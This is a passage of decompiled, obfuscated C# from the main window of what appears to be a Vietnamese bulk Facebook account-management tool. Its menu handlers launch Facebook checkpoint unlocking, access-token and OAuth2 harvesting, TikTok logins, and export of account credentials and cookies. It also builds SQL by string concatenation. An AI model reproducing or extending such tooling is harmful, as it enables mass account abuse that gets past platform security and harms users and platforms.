		gClass.method_6("Unlock282An", true);
		method_11(gClass);
	}

	private void A5939A2E_Click(object sender, EventArgs e)
	{
		fCauHinhGetPageProfile fCauHinhGetPageProfile2 = new fCauHinhGetPageProfile();
		fCauHinhGetPageProfile2.ShowDialog();
		if (fCauHinhGetPageProfile2.bool_0)
		{
			File.WriteAllText("pageprofile.txt", "");
			AD8F2B89 = new List<string>();
			GClass8 gClass = new GClass8();
			gClass.method_6("GetPageProfile", true);
			method_11(gClass);
		}
	}

	private void findIdFacebookToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchFindIdFb());
	}

	private void method_153(object sender, EventArgs e)
	{
		fLocTheoDanhSachUid fLocTheoDanhSachUid2 = new fLocTheoDanhSachUid();
		GClass6.smethod_29(fLocTheoDanhSachUid2);
		if (fLocTheoDanhSachUid2.list_0.Count > 0)
		{
			List<string> e2B = GClass6.FF1E10BB(fLocTheoDanhSachUid2.list_0);
			DataTable f63CAB3F = C68154AC.F933BC34(e2B, F1A2ECB3: true, bool_0: true);
			E2353C8F.Rows.Clear();
			E3A81EBD(f63CAB3F);
			B1A77D35("All");
		}
	}

	private void chatGPTToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchChatGPT());
	}

	private void toolStripMenuItem6_Click(object sender, EventArgs e)
	{
	}

	private void method_154(int AEA2F182)
	{
		string text = GClass6.smethod_33();
		if (string.IsNullOrEmpty(text))
		{
			return;
		}
		List<string> list = new List<string>();
		for (int i = 0; i < E2353C8F.Rows.Count; i++)
		{
			if (Convert.ToBoolean(method_132(i, "cChose")))
			{
				list.Add(method_132(i, "cId"));
			}
		}
		List<string> list2 = new List<string>();
		if (AEA2F182 == 1)
		{
			DataTable dataTable = Class52.E70CE588("DESCRIBE accounts;");
			for (int j = 0; j < dataTable.Rows.Count; j++)
			{
				list2.Add(dataTable.Rows[j]["Field"].ToString());
			}
		}
		else
		{
			DataTable dataTable2 = Class52.E70CE588("pragma table_info(accounts)");
			for (int k = 0; k < dataTable2.Rows.Count; k++)
			{
				string text2 = dataTable2.Rows[k]["name"].ToString();
				if (!(text2 == "") && !(text2 == ""))
				{
					list2.Add(text2);
				}
			}
		}
		string text3 = "INSERT INTO accounts(" + string.Join(",", list2) + ") VALUES ";
		int num = -1;
		int num2 = -1;
		int num3 = -1;
		for (int l = 0; l < list2.Count; l++)
		{
			if (list2[l] == "id")
			{
				num = l;
			}
			else if (list2[l] == "idfile")
			{
				num2 = l;
			}
			else if (list2[l] == "active")
			{
				num3 = l;
			}
		}
		List<string> list3 = new List<string>();
		DataTable dataTable3 = Class52.E70CE588("select " + string.Join(",", list2) + " from accounts WHERE id IN (" + string.Join(",", list) + ")");
		for (int m = 0; m < dataTable3.Rows.Count; m++)
		{
			List<string> list4 = new List<string>();
			for (int n = 0; n < dataTable3.Rows[m].ItemArray.Length; n++)
			{
				if (n == num)
				{
					list4.Add("null");
				}
				else if (n == num2)
				{
					list4.Add("{idfile}");
				}
				else if (n == num3)
				{
					list4.Add(dataTable3.Rows[m][n].ToString());
				}
				else
				{
					list4.Add("'" + dataTable3.Rows[m][n].ToString().Replace("'", "''") + "'");
				}
			}
			list3.Add("(" + string.Join(",", list4) + ")");
		}
		GClass8 gClass = new GClass8();
		gClass.method_6("pre_sql", text3);
		gClass.method_7("column", list2);
		gClass.method_7("data", list3);
		File.WriteAllText(text + "\\data_acc.txt", gClass.method_10());
		GClass24.A83252B5("Xong!");
	}

	private void D1A5DCB4(object sender, EventArgs e)
	{
	}

	private void B69075AE(int int_3)
	{
		string text = GClass6.smethod_34("Cho\u0323n file data acc");
		if (string.IsNullOrEmpty(text))
		{
			return;
		}
		string text2 = File.ReadAllText(text);
		GClass8 gClass = new GClass8(text2, bool_0: true);
		List<string> list = gClass.method_3("data");
		if (list.Count == 0)
		{
			GClass24.A83252B5("Data không đúng định dạng!");
			return;
		}
		string newValue = cbbThuMuc.SelectedValue.ToString();
		List<string> list2 = new List<string>();
		if (int_3 == 1)
		{
			DataTable dataTable = Class52.E70CE588("DESCRIBE accounts;");
			for (int i = 0; i < dataTable.Rows.Count; i++)
			{
				list2.Add(dataTable.Rows[i]["Field"].ToString());
			}
		}
		else
		{
			DataTable dataTable2 = Class52.E70CE588("pragma table_info(accounts)");
			for (int j = 0; j < dataTable2.Rows.Count; j++)
			{
				list2.Add(dataTable2.Rows[j]["name"].ToString());
			}
		}
		List<string> list3 = gClass.method_3("column").Except(list2).ToList();
		if (list3.Count > 0)
		{
			string text3 = "ALTER TABLE accounts ";
			for (int k = 0; k < list3.Count; k++)
			{
				text3 = text3 + "ADD COLUMN " + list3[k] + " TEXT,";
			}
			Class52.D9990236(text3.TrimEnd(','));
		}
		string text4 = gClass.method_1("pre_sql");
		int num = 1000;
		int num2 = Convert.ToInt32(Math.Ceiling(Convert.ToDecimal((double)list.Count * 1.0 / 1000.0)));
		for (int l = 0; l < num2; l++)
		{
			string text5 = text4 + string.Join(",", list.GetRange(num * l, (num * l + num <= list.Count) ? num : (list.Count % num)));
			text5 = text5.Replace("{idfile}", newValue);
			Class52.D9990236(text5);
		}
		btnLoadAcc_Click(null, null);
	}

	private void toolStripMenuItem_37_Click(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("KichHoatPageVhh", true);
		method_11(gClass);
	}

	private void method_155(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("LoginTiktok", true);
		method_11(gClass);
	}

	private void method_156(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		GClass6.smethod_29(new fCauHinhCheckPoint("282"));
		if (!fCauHinhCheckPoint.E904B6B8)
		{
			return;
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbImage") && GClass21.smethod_0("configCheckpoint").method_4("typeImage") == 0)
		{
			string text = GClass21.smethod_0("configCheckpoint").method_1("txtImage");
			if (text == "")
			{
				GClass24.A83252B5("Vui lo\u0300ng chọn đường dẫn folder chứa ảnh", 2);
				return;
			}
			list_2 = GClass6.D32638B4(text);
			if (list_2.Count == 0)
			{
				GClass24.A83252B5("Vui lo\u0300ng thêm a\u0309nh!", 2);
				return;
			}
		}
		GClass8 gClass = new GClass8();
		gClass.method_6("Unlock282An", true);
		method_11(gClass);
	}

	private void eAAAAToolStripMenuItem_Click(object sender, EventArgs e)
	{
		fCauHinhGetToken fCauHinhGetToken2 = new fCauHinhGetToken();
		fCauHinhGetToken2.ShowDialog();
		if (fCauHinhGetToken2.bool_0)
		{
			GClass8 gClass = new GClass8();
			gClass.method_6("GetTokenEAAAAU", true);
			method_11(gClass);
		}
	}

	private void D8272327(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("GetTokenEAAG", true);
		method_11(gClass);
	}

	private void eAABsToolStripMenuItem_Click(object sender, EventArgs e)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("GetTokenEAABs", true);
		method_11(gClass);
	}

	private void golikeToolStripMenuItem_Click(object sender, EventArgs e)
	{
	}

	private void D10166B4_Click(object sender, EventArgs e)
	{
		method_154(0);
	}

	private void DA17F2B9(object sender, EventArgs e)
	{
		method_154(1);
	}

	private void toolStripMenuItem4_Click(object sender, EventArgs e)
	{
		B69075AE(1);
	}

	private void toolStripMenuItem5_Click(object sender, EventArgs e)
	{
		B69075AE(0);
	}

	private void DF2154B8_Click(object sender, EventArgs e)
	{
		method_154(0);
	}

	private void CD201B2E_Click(object sender, EventArgs e)
	{
		B69075AE(0);
	}

	private void toolStripMenuItem_38_Click(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fCauHinhCheckPoint("956"));
			if (fCauHinhCheckPoint.E904B6B8)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("Unlock956An", true);
				method_11(gClass);
			}
		}
	}

	private void FFB00A1A_Click(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass6.smethod_29(new fCauHinhCheckPoint("956"));
			if (fCauHinhCheckPoint.E904B6B8)
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("Unlock956", true);
				gClass.method_6("TypeUnlock956", 3);
				method_11(gClass);
			}
		}
	}

	private void D627ADA5(object sender, EventArgs e)
	{
		int int_0 = 0;
		int int_1 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		Thread thread = new Thread((ThreadStart)delegate
		{
			method_105("start");
			string string_0 = new D182BC38().DEA5CE91("https://minsoftware.xyz/mapdevelopers");
			if (string_0 == "")
			{
				GClass24.A83252B5(GClass18.EB2AF72C("Đã có lỗi xảy ra, vui lòng thử lại sau!"), 2);
			}
			else
			{
				int num = 0;
				while (num < E2353C8F.Rows.Count)
				{
					if (E638E032.smethod_3())
					{
						break;
					}
					if (!Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
					{
						num++;
					}
					else if (int_0 >= int_1)
					{
						Application.DoEvents();
						Thread.Sleep(200);
					}
					else
					{
						Interlocked.Increment(ref int_0);
						int int_2 = num++;
						Thread thread2 = new Thread((ThreadStart)delegate
						{
							try
							{
								string text = method_132(int_2, "cLocation");
								if (text == "")
								{
									text = method_132(int_2, "cCurrentCity");
								}
								if (text == "")
								{
									text = method_132(int_2, "cHometown");
								}
								if (text == "")
								{
									method_123(int_2, GClass18.EB2AF72C("Không ti\u0300m thâ\u0301y location!"));
								}
								else
								{
									method_123(int_2, GClass18.EB2AF72C("Check country..."));
									string json = new D182BC38().DEA5CE91("https://api.opencagedata.com/geocode/v1/json?key=" + string_0 + "&q=" + text.Replace(" Province", "") + "&pretty=1&no_annotations=1");
									string text2 = "";
									try
									{
										text2 = JObject.Parse(json)["results"]![0]!["components"]!["country_code"]!.ToString().ToUpper();
									}
									catch (Exception)
									{
									}
									if (text2 != "")
									{
										A5325FBA(int_2, "cLocation", text2.ToUpper(), "location", bool_6: false);
										method_123(int_2, GClass18.EB2AF72C("Done!"));
									}
									else
									{
										method_123(int_2, GClass18.EB2AF72C("Empty!"));
									}
								}
							}
							catch (Exception)
							{
								method_123(int_2, GClass18.EB2AF72C("Error!"));
							}
							Interlocked.Decrement(ref int_0);
						});
						thread2.IsBackground = true;
						thread2.Start();
					}
				}
			}
			method_105("stop");
		});
		thread.IsBackground = true;
		thread.Start();
	}

	private void toolStripMenuItem10_Click(object sender, EventArgs e)
	{
		BF159C3C("cEmail|cPassMail|cMailRecovery|cPassMailRecovery");
	}

	private void E2307386_Click(object sender, EventArgs e)
	{
		FF8E3214("Pass mail khôi phục");
	}

	private void toolStripMenuItem14_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fTienIchHotmail());
	}

	private void D089A4A9(object sender, EventArgs e)
	{
		int E78927A2 = 0;
		int DD02DB13 = GClass21.smethod_0("configGeneral").method_4("nudHideThread", 10);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
				if (E638E032.smethod_3())
				{
					break;
				}
				if (!Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					num++;
				}
				else if (E78927A2 >= DD02DB13)
				{
					Application.DoEvents();
					Thread.Sleep(200);
				}
				else
				{
					Interlocked.Increment(ref E78927A2);
					int int_0 = num++;
					new Thread((ThreadStart)delegate
					{
						try
						{
							method_123(int_0, "Checking...");
							string text = method_132(int_0, "cEmail");
							string b8B080B = method_132(int_0, "cPassMail");
							string text2 = F70BFBB6.smethod_1(text, b8B080B);
							if (text2 == "")
							{
								method_123(int_0, "Login fail, vui lo\u0300ng login chrome rô\u0300i thư\u0309 la\u0323i!");
							}
							else
							{
								string text3 = F70BFBB6.smethod_3(text2);
								if (text3 == "")
								{
									method_123(int_0, "Get OAuth2 fail!");
								}
								else
								{
									method_123(int_0, "Success");
									A5325FBA(int_0, "cOAuth2", text3, "backup");
								}
							}
						}
						catch (Exception)
						{
						}
						Interlocked.Decrement(ref E78927A2);
					}).Start();
				}
			}
			int tickCount = Environment.TickCount;
			while (E78927A2 > 0 && Environment.TickCount - tickCount <= 60000)
			{
				GClass6.smethod_47(1.0);
			}
			method_105("stop");
		}).Start();
	}

	private void toolStripMenuItem15_Click(object sender, EventArgs e)
	{
		BF159C3C("cEmail|cPassMail|cOAuth2");
	}

	private void D8A23C2F_Click(object sender, EventArgs e)
	{
		if (!method_120())
		{
			return;
		}
		GClass6.smethod_29(new fCauHinhCheckPoint("282"));
		if (!fCauHinhCheckPoint.E904B6B8)
		{
			return;
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbImage") && GClass21.smethod_0("configCheckpoint").method_4("typeImage") == 0)
		{
			string text = GClass21.smethod_0("configCheckpoint").method_1("txtImage");
			if (text == "")
			{
				GClass24.A83252B5("Vui lo\u0300ng chọn đường dẫn folder chứa ảnh", 2);
				return;
			}
			list_2 = GClass6.D32638B4(text);
			if (list_2.Count == 0)
			{
				GClass24.A83252B5("Vui lo\u0300ng thêm a\u0309nh!", 2);
				return;
			}
		}
		GClass8 gClass = new GClass8();
		gClass.method_6("Unlock282", true);
		method_11(gClass);
	}

	private void toolStripMenuItem17_Click(object sender, EventArgs e)
	{
		FF8E3214("OAuth2");
	}

	private void toolStripMenuItem_39_Click(object sender, EventArgs e)
	{
		if (method_120())
		{
			GClass8 gClass = new GClass8();
			gClass.method_6("GetOAuth2", true);
			method_147(gClass);
		}
	}

	private void toolStripMenuItem19_Click(object sender, EventArgs e)
	{
		int C89456A7 = 0;
		int AE293F8 = GClass21.smethod_0("configGeneral").method_4("nudInteractThread", 3);
		E638E032.smethod_4(E0B0C4B5: false);
		new Thread((ThreadStart)delegate
		{
			method_105("start");
			int num = 0;
			while (num < E2353C8F.Rows.Count)
			{
				if (E638E032.smethod_3())
				{
					break;
				}
				if (!Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
				{
					num++;
				}
				else if (C89456A7 >= AE293F8)
				{
					Application.DoEvents();
					Thread.Sleep(200);
				}
				else
				{
					Interlocked.Increment(ref C89456A7);
					int E299402B = num++;
					new Thread((ThreadStart)delegate
					{
						try
						{
							method_123(E299402B, "Checking...");
							string text = method_132(E299402B, "cEmail");
							string b8B080B = method_132(E299402B, "cPassMail");
							string text2 = F70BFBB6.smethod_1(text, b8B080B);
							if (text2 == "")
							{
								method_123(E299402B, "Login fail, vui lo\u0300ng login chrome rô\u0300i thư\u0309 la\u0323i!");
							}
							else
							{
								string text3 = F70BFBB6.smethod_3(text2);
								if (text3 == "")
								{
									method_123(E299402B, "Fail!");
									method_134(E299402B, 1);
								}
								else
								{
									method_123(E299402B, "Success!");
									method_134(E299402B, 2);
									A5325FBA(E299402B, "cOAuth2", text3, "backup");
								}
							}
						}
						catch (Exception)
						{
						}
						Interlocked.Decrement(ref C89456A7);
					}).Start();
				}
			}
			int tickCount = Environment.TickCount;
			while (C89456A7 > 0 && Environment.TickCount - tickCount <= 60000)
			{
				GClass6.smethod_47(1.0);
			}
			method_105("stop");
		}).Start();
	}

	private void CC8ACD25_Click(object sender, EventArgs e)
	{
		int B10B3C18 = 0;
		int int_0 = 10;
		new Thread((ThreadStart)delegate
		{
			int num = 0;
			while (num < E2353C8F.RowCount)
			{
				if (!Convert.ToBoolean(method_132(num, "cChose")))
				{
					num++;
				}
				else if (B10B3C18 >= int_0)
				{
					Application.DoEvents();
					Thread.Sleep(200);
				}
				else
				{
					Interlocked.Increment(ref B10B3C18);
					int int_ = num++;
					new Thread((ThreadStart)delegate
					{
						method_123(int_, "Checking...");
						try
						{
							string text = method_132(int_, "cEmail").Trim().ToLower();
							string text2 = method_132(int_, "cEmail2").Trim().ToLower();
							if (text == "" || text2 == "")
							{
								method_123(int_, GClass18.EB2AF72C("Không đu\u0309 thông tin!"));
								return;
							}
							if (text2.Contains(text))
							{
								method_123(int_, "Yes");
							}
							else
							{
								method_123(int_, "No");
							}
						}
						catch
						{
						}
						Interlocked.Decrement(ref B10B3C18);
					}).Start();
				}
			}
		}).Start();
	}

	protected override void Dispose(bool A1342C8A)
	{
		if (A1342C8A && icontainer_0 != null)
		{
			icontainer_0.Dispose();
		}
		base.Dispose(A1342C8A);
	}

	private void InitializeComponent()
	{
            this.components = new System.ComponentModel.Container();
            System.ComponentModel.ComponentResourceManager resources = new System.ComponentModel.ComponentResourceManager(typeof(fMain));
            System.Windows.Forms.DataGridViewCellStyle dataGridViewCellStyle1 = new System.Windows.Forms.DataGridViewCellStyle();
            System.Windows.Forms.DataGridViewCellStyle dataGridViewCellStyle11 = new System.Windows.Forms.DataGridViewCellStyle();
            System.Windows.Forms.DataGridViewCellStyle dataGridViewCellStyle9 = new System.Windows.Forms.DataGridViewCellStyle();
            this.D51628AA = new System.Windows.Forms.ContextMenuStrip(this.components);
            this.CF191116 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_4 = new System.Windows.Forms.ToolStripMenuItem();
            this.liveToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.tinhTrangToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_8 = new System.Windows.Forms.ToolStripMenuItem();
            this.B889E33A = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_27 = new System.Windows.Forms.ToolStripMenuItem();
            this.C1AD6905 = new System.Windows.Forms.ToolStripMenuItem();
            this.B00A2BA4 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_31 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem1 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_28 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_29 = new System.Windows.Forms.ToolStripMenuItem();
            this.C39DC4BC = new System.Windows.Forms.ToolStripMenuItem();
            this.C41A1ABA = new System.Windows.Forms.ToolStripMenuItem();
            this.B29925BF = new System.Windows.Forms.ToolStripMenuItem();
            this.AEBA3BBA = new System.Windows.Forms.ToolStripMenuItem();
            this.cookieToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.mailToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.AC8D3F11 = new System.Windows.Forms.ToolStripMenuItem();
            this.ACB954BC = new System.Windows.Forms.ToolStripMenuItem();
            this.uidPassToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.EE340208 = new System.Windows.Forms.ToolStripMenuItem();
            this.mailPassMailToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.CC0C5BAB = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem10 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem15 = new System.Windows.Forms.ToolStripMenuItem();
            this.uidPassTokenCookieToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.uidPassTokenCookieMailPassMailToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.A3941C33 = new System.Windows.Forms.ToolStripMenuItem();
            this.useragentToolStripMenuItem1 = new System.Windows.Forms.ToolStripMenuItem();
            this.AA388FB4 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_11 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_2 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_18 = new System.Windows.Forms.ToolStripMenuItem();
            this.FFAC09B7 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_3 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkCookieToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.D126AF35 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkInfoUIDToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_25 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_26 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkInfoUidtokenTrungGianToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.C2974C88 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_5 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkAvatarToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_30 = new System.Windows.Forms.ToolStripMenuItem();
            this.A60FF7B2 = new System.Windows.Forms.ToolStripMenuItem();
            this.AF3E8E8A = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_13 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkProxyToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_7 = new System.Windows.Forms.ToolStripMenuItem();
            this.A6386290 = new System.Windows.Forms.ToolStripMenuItem();
            this.C4B4DE2D = new System.Windows.Forms.ToolStripMenuItem();
            this.AA9A433F = new System.Windows.Forms.ToolStripMenuItem();
            this.A21D630E = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_9 = new System.Windows.Forms.ToolStripMenuItem();
            this.D538FAB6 = new System.Windows.Forms.ToolStripMenuItem();
            this.E8BD0380 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem17 = new System.Windows.Forms.ToolStripMenuItem();
            this.BB26060A = new System.Windows.Forms.ToolStripMenuItem();
            this.useragentToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.proxyToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.D407A816 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_12 = new System.Windows.Forms.ToolStripMenuItem();
            this.BE915C0A = new System.Windows.Forms.ToolStripMenuItem();
            this.E2307386 = new System.Windows.Forms.ToolStripMenuItem();
            this.phoneToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem11 = new System.Windows.Forms.ToolStripMenuItem();
            this.D6BBF4A9 = new System.Windows.Forms.ToolStripMenuItem();
            this.E7300EAD = new System.Windows.Forms.ToolStripMenuItem();
            this.databaseToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_32 = new System.Windows.Forms.ToolStripMenuItem();
            this.A62C6C04 = new System.Windows.Forms.ToolStripMenuItem();
            this.mnuChucNang = new System.Windows.Forms.ToolStripMenuItem();
            this.lToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.locTrungToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_24 = new System.Windows.Forms.ToolStripMenuItem();
            this.taoShortcutChromeToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.A22827B7 = new System.Windows.Forms.ToolStripMenuItem();
            this.AB393609 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_14 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_19 = new System.Windows.Forms.ToolStripMenuItem();
            this.DE0C6198 = new System.Windows.Forms.ToolStripMenuItem();
            this.C30AD5A6 = new System.Windows.Forms.ToolStripMenuItem();
            this.DF2154B8 = new System.Windows.Forms.ToolStripMenuItem();
            this.CD201B2E = new System.Windows.Forms.ToolStripMenuItem();
            this.dDToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_21 = new System.Windows.Forms.ToolStripMenuItem();
            this.DC298CBF = new System.Windows.Forms.ToolStripMenuItem();
            this.CC8ACD25 = new System.Windows.Forms.ToolStripMenuItem();
            this.chToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.getTokenEAAAAToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.eAAAAToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.E9339326 = new System.Windows.Forms.ToolStripMenuItem();
            this.eAABsToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_36 = new System.Windows.Forms.ToolStripMenuItem();
            this.E8ACD61B = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_34 = new System.Windows.Forms.ToolStripMenuItem();
            this.A5939A2E = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem6 = new System.Windows.Forms.ToolStripMenuItem();
            this.D10166B4 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem8 = new System.Windows.Forms.ToolStripMenuItem();
            this.EF3483BD = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem5 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem4 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_37 = new System.Windows.Forms.ToolStripMenuItem();
            this.FD8D7991 = new System.Windows.Forms.ToolStripMenuItem();
            this.loginHotmailToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_22 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_23 = new System.Windows.Forms.ToolStripMenuItem();
            this.E4A6C2B5 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_39 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem19 = new System.Windows.Forms.ToolStripMenuItem();
            this.profileToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.F383648F = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_10 = new System.Windows.Forms.ToolStripMenuItem();
            this.donDepProfileToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_15 = new System.Windows.Forms.ToolStripMenuItem();
            this.C396F210 = new System.Windows.Forms.ToolStripMenuItem();
            this.dataBackupGroupToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.backupGroupToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.FCB980A8 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_35 = new System.Windows.Forms.ToolStripMenuItem();
            this.A826D03E = new System.Windows.Forms.ToolStripMenuItem();
            this.giaiCheckpointToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_20 = new System.Windows.Forms.ToolStripMenuItem();
            this.D8A23C2F = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem18 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_33 = new System.Windows.Forms.ToolStripMenuItem();
            this.FFB00A1A = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_38 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_6 = new System.Windows.Forms.ToolStripMenuItem();
            this.getTokenEAAAAUToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.getTokenEAAAAUBToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.bunifuDragControl_0 = new Bunifu.Framework.UI.BunifuDragControl(this.components);
            this.D7361528 = new System.Windows.Forms.Panel();
            this.picLanguage = new System.Windows.Forms.PictureBox();
            this.pictureBox1 = new System.Windows.Forms.PictureBox();
            this.btnMinimize = new System.Windows.Forms.Button();
            this.btnMaximize = new System.Windows.Forms.Button();
            this.FD0D3133 = new System.Windows.Forms.Button();
            this.bunifuCustomLabel1 = new Bunifu.Framework.UI.BunifuCustomLabel();
            this.B509E091 = new System.Windows.Forms.MenuStrip();
            this.toolStripMenuItem_0 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_1 = new System.Windows.Forms.ToolStripMenuItem();
            this.AB3F03B7 = new System.Windows.Forms.ToolStripMenuItem();
            this.FE1CD712 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_16 = new System.Windows.Forms.ToolStripMenuItem();
            this.findIdFacebookToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.checkLiveUidToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.checkProxyToolStripMenuItem1 = new System.Windows.Forms.ToolStripMenuItem();
            this.B30CA8B2 = new System.Windows.Forms.ToolStripMenuItem();
            this.B18E4084 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem_17 = new System.Windows.Forms.ToolStripMenuItem();
            this.checkStatusXproxyToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem2 = new System.Windows.Forms.ToolStripMenuItem();
            this.toolStripMenuItem14 = new System.Windows.Forms.ToolStripMenuItem();
            this.testSpinTextToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.A4944B99 = new System.Windows.Forms.ToolStripMenuItem();
            this.chatGPTToolStripMenuItem = new System.Windows.Forms.ToolStripMenuItem();
            this.D9190FA0 = new System.Windows.Forms.ToolStripMenuItem();
            this.bunifuDragControl_1 = new Bunifu.Framework.UI.BunifuDragControl(this.components);
            this.toolTip_0 = new System.Windows.Forms.ToolTip(this.components);
            this.D4A7DE86 = new System.Windows.Forms.Button();
            this.AddFileAccount = new System.Windows.Forms.Button();
            this.btnDeleteFile = new System.Windows.Forms.Button();
            this.FB165181 = new System.Windows.Forms.Button();
            this.btnLoadAcc = new System.Windows.Forms.Button();
            this.DA036314 = new System.Windows.Forms.Panel();
            this.lblTrangThai = new System.Windows.Forms.Label();
            this.miniToolStrip = new System.Windows.Forms.StatusStrip();
            this.toolStripStatusLabel1 = new System.Windows.Forms.ToolStripStatusLabel();
            this.D2ABB600 = new System.Windows.Forms.ToolStripStatusLabel();
            this.A787E619 = new System.Windows.Forms.ToolStripStatusLabel();
            this.lblKey = new System.Windows.Forms.ToolStripStatusLabel();
            this.toolStripStatusLabel8 = new System.Windows.Forms.ToolStripStatusLabel();
